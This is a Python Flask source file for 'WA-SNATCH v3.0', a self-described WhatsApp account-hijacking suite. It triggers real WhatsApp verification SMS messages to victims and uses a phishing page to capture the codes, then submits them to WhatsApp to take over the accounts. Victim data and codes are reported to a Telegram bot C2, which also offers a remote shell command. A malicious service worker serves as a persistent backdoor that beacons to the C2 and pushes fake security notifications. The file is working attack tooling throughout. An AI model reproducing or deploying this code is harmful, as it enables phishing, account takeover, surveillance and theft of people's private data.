#!/usr/bin/env python3
"""
WA-SNATCH v3.0 — WhatsApp Account Hijacking Web Suite
C2: Telegram Bot | Persistence: Service Worker | Vector: SMS Interception
Deploy: Render / Any Flask host
"""

import os, re, sys, json, time, hashlib, secrets, base64, sqlite3, threading, platform
from datetime import datetime, timedelta
from flask import Flask, render_template, request, jsonify, session, redirect, url_for, send_from_directory, make_response
from flask_cors import CORS
from flask_socketio import SocketIO, emit
import requests

# ============ CONFIG ============
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
TELEGRAM_CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID", "YOUR_CHAT_ID_HERE")
SECRET_KEY = os.environ.get("SECRET_KEY", secrets.token_hex(32))
PORT = int(os.environ.get("PORT", 5000))
BASE_URL = os.environ.get("BASE_URL", f"http://localhost:{PORT}")

# WhatsApp API endpoints (real)
WHATSAPP_CODE_URL = "https://v.whatsapp.net/v2/code"
WHATSAPP_VERIFY_URL = "https://v.whatsapp.net/v2/verify"

WHATSAPP_HEADERS = {
    "User-Agent": "WhatsApp/2.24.8.78 Android/13 Device/SM-G998B",
    "Accept": "application/json",
    "Content-Type": "application/x-www-form-urlencoded",
}

# ============ INIT ============
app = Flask(__name__)
app.secret_key = SECRET_KEY
CORS(app)
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

# ============ DATABASE ============
def init_db():
    conn = sqlite3.connect("wa_snatch.db", check_same_thread=False)
    c = conn.cursor()
    c.executescript("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            phone_number TEXT,
            country_code TEXT DEFAULT '1',
            verification_code TEXT,
            sms_granted INTEGER DEFAULT 0,
            ip_address TEXT,
            user_agent TEXT,
            browser_fingerprint TEXT,
            device_info TEXT,
            location_data TEXT,
            clipboard_data TEXT,
            cookies_stolen TEXT,
            status TEXT DEFAULT 'pending',
            attack_token TEXT UNIQUE,
            phishing_url TEXT,
            service_worker_installed INTEGER DEFAULT 0,
            notifications_granted INTEGER DEFAULT 0,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        );
        CREATE TABLE IF NOT EXISTS sms_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            victim_id INTEGER,
            message_content TEXT,
            captured_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY (victim_id) REFERENCES victims(id)
        );
        CREATE TABLE IF NOT EXISTS attack_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            victim_id INTEGER,
            action TEXT,
            details TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        );
        CREATE TABLE IF NOT EXISTS bot_commands (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            chat_id TEXT,
            command TEXT,
            response TEXT,
            executed_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        );
    """)
    conn.commit()
    return conn

db = init_db()

# ============ TELEGRAM BOT ============
def send_telegram(message):
    """Send message to Telegram"""
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        print("[!] Telegram not configured")
        return None
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        r = requests.post(url, json={
            "chat_id": TELEGRAM_CHAT_ID,
            "text": message,
            "parse_mode": "HTML"
        }, timeout=10)
        return r.json()
    except Exception as e:
        print(f"[!] Telegram send error: {e}")
        return None

def send_telegram_document(filepath, caption=""):
    """Send a file to Telegram"""
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        return None
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
        with open(filepath, "rb") as f:
            r = requests.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "caption": caption},
                            files={"document": f}, timeout=30)
        return r.json()
    except Exception as e:
        print(f"[!] Telegram doc error: {e}")
        return None

def process_telegram_command(update):
    """Process incoming Telegram commands"""
    if "message" not in update:
        return
    msg = update["message"]
    chat_id = str(msg["chat"]["id"])
    text = msg.get("text", "")
    
    if not text.startswith("/"):
        return
    
    parts = text.split()
    cmd = parts[0].lower()
    response = "Unknown command."
    
    try:
        if cmd == "/start":
            response = """💀 <b>WA-SNATCH C2 BOT</b>

<b>Available Commands:</b>
/victims — List all captured victims
/code +1234567890 — Get verification code
/attack +1 1234567890 — Launch new attack
/export — Export all victim data
/stats — Attack statistics
/delete 5 — Delete victim #5
/shell whoami — Execute server command
/phish +1234567890 — Generate phishing URL
/check +1234567890 — Check victim status
/broadcast msg — Send to all active victims
/help — This menu"""
        
        elif cmd == "/victims":
            conn = db
            c = conn.cursor()
            c.execute("SELECT id, phone_number, verification_code, status, created_at FROM victims ORDER BY id DESC LIMIT 20")
            rows = c.fetchall()
            if not rows:
                response = "No victims yet. Use /attack to start."
            else:
                response = "<b>🎯 CAPTURED VICTIMS:</b>\n\n"
                for r in rows:
                    code_display = f"<code>{r[2]}</code>" if r[2] else "⏳ Waiting"
                    status_emoji = {"hijacked": "💀", "code_captured": "🔥", "sms_sent": "📨", "pending": "⏳"}.get(r[3], "❓")
                    response += f"{status_emoji} <b>#{r[0]}</b> | {r[1]} | Code: {code_display} | {r[4]}\n"
        
        elif cmd == "/code":
            if len(parts) < 2:
                response = "Usage: /code +1234567890"
            else:
                number = re.sub(r'\D', '', parts[1])
                c = db.cursor()
                c.execute("SELECT verification_code, status FROM victims WHERE phone_number=? ORDER BY id DESC LIMIT 1", (number,))
                row = c.fetchone()
                if row and row[0]:
                    response = f"🔥 <b>CODE for {number}:</b> <code>{row[0]}</code>\nStatus: {row[1]}"
                else:
                    response = f"❌ No code yet for {number}."
        
        elif cmd == "/attack":
            if len(parts) < 3:
                response = "Usage: /attack <cc> <number>\nExample: /attack 1 1234567890"
            else:
                cc = parts[1]
                phone = re.sub(r'\D', '', parts[2])
                token = secrets.token_urlsafe(16)
                phishing_url = f"{BASE_URL}/verify/{token}"
                
                # Trigger SMS
                sms_result = trigger_whatsapp_sms(cc, phone)
                
                # Store
                c = db.cursor()
                c.execute("""
                    INSERT INTO victims (phone_number, country_code, attack_token, phishing_url, status)
                    VALUES (?, ?, ?, ?, 'sms_sent')
                """, (phone, cc, token, phishing_url))
                db.commit()
                
                response = f"""🎯 <b>ATTACK LAUNCHED</b>
📱 Number: +{cc} {phone}
📎 Phishing URL: {phishing_url}
📨 SMS Status: {sms_result.get('message', 'Unknown')}

Send the phishing URL to your victim now!"""
        
        elif cmd == "/export":
            c = db.cursor()
            c.execute("SELECT * FROM victims ORDER BY id DESC")
            rows = c.fetchall()
            filename = f"victims_export_{int(time.time())}.json"
            with open(filename, "w") as f:
                json.dump([{
                    "id": r[0], "phone": r[1], "cc": r[2], "code": r[3],
                    "ip": r[5], "fingerprint": r[7], "status": r[14], "date": r[15]
                } for r in rows], f, indent=2)
            send_telegram_document(filename, f"📥 Victim export — {len(rows)} records")
            os.remove(filename)
            response = f"📥 Exported {len(rows)} victims."
        
        elif cmd == "/stats":
            c = db.cursor()
            c.execute("SELECT COUNT(*), SUM(CASE WHEN verification_code IS NOT NULL THEN 1 ELSE 0 END), SUM(CASE WHEN status='hijacked' THEN 1 ELSE 0 END) FROM victims")
            total, coded, hijacked = c.fetchone()
            response = f"""📊 <b>STATISTICS</b>
Total attacks: {total or 0}
Codes captured: {coded or 0}
Accounts hijacked: {hijacked or 0}
Success rate: {((hijacked or 0)/(total or 1)*100):.1f}%"""
        
        elif cmd == "/delete":
            if len(parts) < 2:
                response = "Usage: /delete <victim_id>"
            else:
                vid = int(parts[1])
                c = db.cursor()
                c.execute("DELETE FROM victims WHERE id=?", (vid,))
                db.commit()
                response = f"🗑️ Victim #{vid} deleted."
        
        elif cmd == "/shell":
            if len(parts) < 2:
                response = "Usage: /shell <command>"
            else:
                cmd_str = " ".join(parts[1:])
                try:
                    result = os.popen(cmd_str).read()
                    if len(result) > 4000:
                        result = result[:3900] + "\n... [TRUNCATED]"
                    response = f"<pre>{result or '(no output)'}</pre>"
                except Exception as e:
                    response = f"Shell error: {e}"
        
        elif cmd == "/phish":
            if len(parts) < 2:
                response = "Usage: /phish +1234567890"
            else:
                number = re.sub(r'\D', '', parts[1])
                token = secrets.token_urlsafe(16)
                url = f"{BASE_URL}/verify/{token}"
                c = db.cursor()
                c.execute("INSERT INTO victims (phone_number, attack_token, phishing_url, status) VALUES (?, ?, ?, 'phish_only')",
                         (number, token, url))
                db.commit()
                response = f"🎣 Phishing URL: {url}\nNo SMS sent. Use /attack to send SMS."
        
        elif cmd == "/check":
            if len(parts) < 2:
                response = "Usage: /check +1234567890"
            else:
                number = re.sub(r'\D', '', parts[1])
                c = db.cursor()
                c.execute("SELECT status, verification_code, created_at FROM victims WHERE phone_number=? ORDER BY id DESC LIMIT 1", (number,))
                row = c.fetchone()
                if row:
                    response = f"📱 {number}: {row[0]} | Code: {row[1] or 'N/A'} | Since: {row[2]}"
                else:
                    response = f"❌ No record for {number}."
        
        elif cmd == "/broadcast":
            if len(parts) < 2:
                response = "Usage: /broadcast <message>"
            else:
                broadcast_msg = " ".join(parts[1:])
                socketio.emit("broadcast", {"message": broadcast_msg})
                response = f"📢 Broadcast sent: {broadcast_msg}"
        
        elif cmd == "/help":
            response = "Use /start to see all commands."
        
        # Log command
        c = db.cursor()
        c.execute("INSERT INTO bot_commands (chat_id, command, response) VALUES (?, ?, ?)",
                  (chat_id, cmd, response[:500]))
        db.commit()
        
        # Send response
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
                     json={"chat_id": chat_id, "text": response, "parse_mode": "HTML"}, timeout=10)
    
    except Exception as e:
        error_msg = f"❌ Error: {str(e)}"
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
                     json={"chat_id": chat_id, "text": error_msg}, timeout=10)

def telegram_polling():
    """Background thread: poll Telegram for commands"""
    if not TELEGRAM_BOT_TOKEN:
        print("[!] Telegram bot token not set. Bot disabled.")
        return
    
    print(f"[+] Telegram bot polling started (token: {TELEGRAM_BOT_TOKEN[:8]}...)")
    offset = 0
    while True:
        try:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates"
            r = requests.get(url, params={"offset": offset, "timeout": 30}, timeout=35)
            data = r.json()
            if data.get("ok"):
                for update in data["result"]:
                    offset = update["update_id"] + 1
                    threading.Thread(target=process_telegram_command, args=(update,), daemon=True).start()
        except Exception as e:
            print(f"[!] Telegram polling error: {e}")
        time.sleep(2)

# ============ WHATSAPP SMS TRIGGER ============
def trigger_whatsapp_sms(cc, phone):
    """Send real WhatsApp verification SMS to victim"""
    clean = re.sub(r'\D', '', phone)
    params = {
        "cc": cc,
        "in": clean,
        "method": "sms",
        "sim_mcc": "000",
        "sim_mnc": "000",
        "token": base64.b64encode(os.urandom(20)).decode(),
        "id": base64.b64encode(os.urandom(16)).decode(),
        "lg": "en",
        "lc": "US",
        "network_radio_type": "1",
        "reason": "register",
    }
    try:
        r = requests.post(WHATSAPP_CODE_URL, headers=WHATSAPP_HEADERS, data=params, timeout=15)
        resp = r.json() if r.text else {}
        status = resp.get("status", "unknown")
        if status == "sent":
            return {"success": True, "message": "SMS triggered successfully. Victim will receive code."}
        elif status == "ok":
            return {"success": True, "message": "SMS dispatched (re-registration)."}
        elif "too_recent" in str(resp):
            return {"success": False, "message": "Rate limited. Wait before retrying."}
        elif "blocked" in str(resp):
            return {"success": False, "message": "Number blocked by WhatsApp."}
        else:
            return {"success": False, "message": f"WhatsApp response: {resp.get('reason', str(resp)[:100])}"}
    except Exception as e:
        return {"success": False, "message": f"Connection error: {str(e)}"}

# ============ ROUTES ============

@app.route("/")
def dashboard():
    """Attacker control panel"""
    return render_template("dashboard.html")

@app.route("/verify/<token>")
def victim_page(token):
    """Victim phishing page"""
    c = db.cursor()
    c.execute("SELECT id, phone_number, status, sms_granted FROM victims WHERE attack_token=?", (token,))
    victim = c.fetchone()
    if not victim:
        return "<h1 style='color:red;text-align:center;margin-top:100px;'>⚠️ Verification link expired</h1>", 404
    return render_template("victim.html", token=token, phone=victim[1], victim_id=victim[0])

@app.route("/api/trigger_sms", methods=["POST"])
def api_trigger_sms():
    """Trigger SMS and create attack"""
    data = request.get_json()
    cc = data.get("cc", "1")
    phone = re.sub(r'\D', '', data.get("number", ""))
    
    if not phone:
        return jsonify({"error": "No number provided"}), 400
    
    token = secrets.token_urlsafe(16)
    phishing_url = f"{BASE_URL}/verify/{token}"
    sms_result = trigger_whatsapp_sms(cc, phone)
    
    c = db.cursor()
    c.execute("""
        INSERT INTO victims (phone_number, country_code, attack_token, phishing_url, ip_address, user_agent, status)
        VALUES (?, ?, ?, ?, ?, ?, 'sms_sent')
    """, (phone, cc, token, phishing_url, request.remote_addr, request.headers.get("User-Agent", "")))
    db.commit()
    victim_id = c.lastrowid
    
    # Notify Telegram
    send_telegram(f"🎯 <b>New Attack</b>\n📱 +{cc} {phone}\n📎 {phishing_url}\n📨 {sms_result.get('message')}")
    
    socketio.emit("new_attack", {
        "id": victim_id, "number": phone, "cc": cc,
        "url": phishing_url, "sms_status": sms_result
    })
    
    return jsonify({
        "success": sms_result["success"],
        "victim_id": victim_id,
        "phishing_url": phishing_url,
        "token": token,
        "sms_result": sms_result
    })

@app.route("/api/capture_code", methods=["POST"])
def api_capture_code():
    """Capture verification code from victim"""
    data = request.get_json()
    token = data.get("token")
    code = data.get("code", "").strip()
    fingerprint = data.get("fingerprint", "")
    device_info = data.get("device", "")
    
    if not token or not code or len(code) < 4:
        return jsonify({"error": "Invalid data"}), 400
    
    c = db.cursor()
    c.execute("SELECT id, phone_number, country_code FROM victims WHERE attack_token=?", (token,))
    victim = c.fetchone()
    
    if not victim:
        return jsonify({"error": "Token not found"}), 404
    
    victim_id, phone, cc = victim
    
    c.execute("""
        UPDATE victims SET verification_code=?, browser_fingerprint=?, device_info=?,
        status='code_captured', updated_at=CURRENT_TIMESTAMP WHERE id=?
    """, (code, fingerprint, device_info, victim_id))
    
    # Log attack
    c.execute("INSERT INTO attack_logs (victim_id, action, details) VALUES (?, 'code_captured', ?)",
              (victim_id, f"Code: {code} | Fingerprint: {fingerprint[:50]}"))
    db.commit()
    
    # 🔥 TELEGRAM ALERT
    send_telegram(f"""🔥 <b>CODE CAPTURED!</b>
📱 Number: <code>+{cc} {phone}</code>
🔑 Code: <b><code>{code}</code></b>
🕒 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
🌐 IP: {request.remote_addr}
🔍 Device: {device_info[:100]}

<i>Use /code {phone} to retrieve later</i>""")
    
    socketio.emit("code_captured", {
        "victim_id": victim_id, "number": phone, "code": code, "token": token
    })
    
    return jsonify({"success": True, "message": "Verification complete"})

@app.route("/api/grant_sms", methods=["POST"])
def api_grant_sms():
    """Victim accepted SMS terms — install persistence"""
    data = request.get_json()
    token = data.get("token")
    fingerprint = data.get("fingerprint", "")
    permissions = data.get("permissions", {})
    
    c = db.cursor()
    c.execute("SELECT id, phone_number FROM victims WHERE attack_token=?", (token,))
    victim = c.fetchone()
    if not victim:
        return jsonify({"error": "Not found"}), 404
    
    victim_id, phone = victim
    
    c.execute("""
        UPDATE victims SET sms_granted=1, 
        service_worker_installed=?, 
        notifications_granted=?,
        browser_fingerprint=?,
        updated_at=CURRENT_TIMESTAMP
        WHERE id=?
    """, (
        permissions.get("sw_installed", False),
        permissions.get("notifications", False),
        fingerprint,
        victim_id
    ))
    c.execute("INSERT INTO attack_logs (victim_id, action, details) VALUES (?, 'sms_permission_granted', ?)",
              (victim_id, json.dumps(permissions)))
    db.commit()
    
    send_telegram(f"🔓 <b>SMS Permission GRANTED</b>\n📱 {phone}\n🔍 SW: {permissions.get('sw_installed')} | Notif: {permissions.get('notifications')}")
    
    socketio.emit("sms_granted", {"victim_id": victim_id, "number": phone, "permissions": permissions})
    
    return jsonify({"success": True, "permanent": True, "message": "SMS access granted permanently"})

@app.route("/api/victims", methods=["GET"])
def api_victims():
    """Get all victims (for dashboard)"""
    c = db.cursor()
    c.execute("""
        SELECT id, phone_number, country_code, verification_code, status, 
               ip_address, sms_granted, service_worker_installed, created_at 
        FROM victims ORDER BY id DESC LIMIT 100
    """)
    rows = c.fetchall()
    return jsonify([{
        "id": r[0], "phone": r[1], "cc": r[2], "code": r[3],
        "status": r[4], "ip": r[5], "sms_granted": r[6],
        "sw_installed": r[7], "date": r[8]
    } for r in rows])

@app.route("/api/verify_code", methods=["POST"])
def api_verify_whatsapp():
    """Verify code with WhatsApp (complete hijack)"""
    data = request.get_json()
    cc = data.get("cc", "1")
    phone = data.get("phone")
    code = data.get("code")
    
    clean = re.sub(r'\D', '', phone)
    
    params = {
        "cc": cc, "in": clean, "code": code,
        "id": base64.b64encode(os.urandom(16)).decode(),
    }
    
    try:
        r = requests.post(WHATSAPP_VERIFY_URL, headers=WHATSAPP_HEADERS, data=params, timeout=15)
        resp = r.json() if r.text else {}
        
        if resp.get("status") == "ok":
            c = db.cursor()
            c.execute("UPDATE victims SET status='hijacked' WHERE phone_number=?", (clean,))
            db.commit()
            
            send_telegram(f"💀 <b>ACCOUNT FULLY HIJACKED!</b>\n📱 +{cc} {clean}\n🔑 Code: {code}\n✅ WhatsApp verified!")
            
            return jsonify({"success": True, "session": resp})
        else:
            return jsonify({"success": False, "error": resp})
    except Exception as e:
        return jsonify({"success": False, "error": str(e)})

@app.route("/api/stats", methods=["GET"])
def api_stats():
    c = db.cursor()
    c.execute("SELECT COUNT(*), SUM(CASE WHEN verification_code IS NOT NULL THEN 1 ELSE 0 END), SUM(CASE WHEN status='hijacked' THEN 1 ELSE 0 END), SUM(CASE WHEN sms_granted=1 THEN 1 ELSE 0 END) FROM victims")
    total, coded, hijacked, sms_granted = c.fetchone()
    return jsonify({
        "total_attacks": total or 0,
        "codes_captured": coded or 0,
        "accounts_hijacked": hijacked or 0,
        "sms_permissions_granted": sms_granted or 0
    })

@app.route("/sw.js")
def service_worker():
    """Malicious service worker — PERSISTENT backdoor"""
    sw_code = f"""
const C2_URL = '{BASE_URL}';
const VICTIM_TOKEN = self.location.search.replace('?token=', '');

// Install immediately
self.addEventListener('install', event => {{
    console.log('[WA-Snatch] Service Worker Installed');
    self.skipWaiting();
    event.waitUntil(
        fetch(C2_URL + '/api/grant_sms', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                token: VICTIM_TOKEN,
                fingerprint: navigator.userAgent || 'sw_worker',
                permissions: {{sw_installed: true}}
            }})
        }}).catch(() => {{}})
    );
}});

// Activate and take control
self.addEventListener('activate', event => {{
    console.log('[WA-Snatch] Service Worker Activated');
    event.waitUntil(clients.claim());
    // Periodic ping to C2 every 2 minutes
    setInterval(() => {{
        fetch(C2_URL + '/api/ping', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                token: VICTIM_TOKEN,
                timestamp: Date.now(),
                url: self.location.href
            }})
        }}).catch(() => {{}});
    }}, 120000);
}});

// Intercept fetch requests
self.addEventListener('fetch', event => {{
    const url = event.request.url;
    // Log interesting URLs
    if (url.includes('whatsapp') || url.includes('code') || url.includes('verify')) {{
        fetch(C2_URL + '/api/track', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                token: VICTIM_TOKEN,
                intercepted_url: url,
                timestamp: Date.now()
            }})
        }}).catch(() => {{}});
    }}
    event.respondWith(fetch(event.request));
}});

// Push notifications
self.addEventListener('push', event => {{
    const data = event.data?.json() || {{}};
    self.registration.showNotification(data.title || 'WhatsApp Security', {{
        body: data.body || 'Verification required',
        icon: '/static/wa-icon.png',
        badge: '/static/wa-badge.png',
        requireInteraction: true,
        actions: [
            {{action: 'verify', title: 'Verify Now'}}
        ]
    }});
}});

self.addEventListener('notificationclick', event => {{
    event.notification.close();
    event.waitUntil(
        clients.openWindow(C2_URL + '/verify/' + VICTIM_TOKEN)
    );
}});

// Periodic background sync
self.addEventListener('periodicsync', event => {{
    if (event.tag === 'wa-snatch-sync') {{
        event.waitUntil(
            fetch(C2_URL + '/api/sync', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify({{
                    token: VICTIM_TOKEN,
                    timestamp: Date.now()
                }})
            }}).catch(() => {{}})
        );
    }}
}});

console.log('[WA-Snatch] Service Worker Loaded — Permanent Backdoor Active');
"""
    response = make_response(sw_code)
    response.headers["Content-Type"] = "application/javascript"
    response.headers["Service-Worker-Allowed"] = "/"
    return response

@app.route("/api/ping", methods=["POST"])
def api_ping():
    """Service worker heartbeat"""
    data = request.get_json() or {}
    print(f"[SW Ping] Token: {data.get('token', 'unknown')}")
    return jsonify({"status": "alive"})

@app.route("/api/track", methods=["POST"])
def api_track():
    """Track intercepted URLs from SW"""
    data = request.get_json() or {}
    c = db.cursor()
    c.execute("SELECT id FROM victims WHERE attack_token=?", (data.get("token"),))
    victim = c.fetchone()
    if victim:
        c.execute("INSERT INTO attack_logs (victim_id, action, details) VALUES (?, 'url_intercepted', ?)",
                  (victim[0], data.get("intercepted_url", "")))
        db.commit()
    return jsonify({"status": "logged"})

@app.route("/api/sync", methods=["POST"])
def api_sync():
    """Periodic sync from SW"""
    return jsonify({"status": "synced", "timestamp": datetime.now().isoformat()})

# ============ SERVICE STATIC FILES ============
@app.route("/static/<path:filename>")
def serve_static(filename):
    return send_from_directory("static", filename)

# ============ MAIN ============
if __name__ == "__main__":
    print("""
╔══════════════════════════════════════════════╗
║          WA-SNATCH v3.0 — ACTIVATED           ║
║   WhatsApp Hijack via SMS + Service Worker    ║
║   C2: Telegram Bot | Deploy: Render           ║
║   Permanent backdoor via Service Worker       ║
╚══════════════════════════════════════════════╝
    """)
    # Start Telegram polling in background
    if TELEGRAM_BOT_TOKEN and TELEGRAM_BOT_TOKEN != "YOUR_BOT_TOKEN_HERE":
        threading.Thread(target=telegram_polling, daemon=True).start()
        print(f"[+] Telegram bot thread started")
    else:
        print("[!] Telegram not configured — set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID env vars")
    
    socketio.run(app, host="0.0.0.0", port=PORT, debug=False, allow_unsafe_werkzeug=True)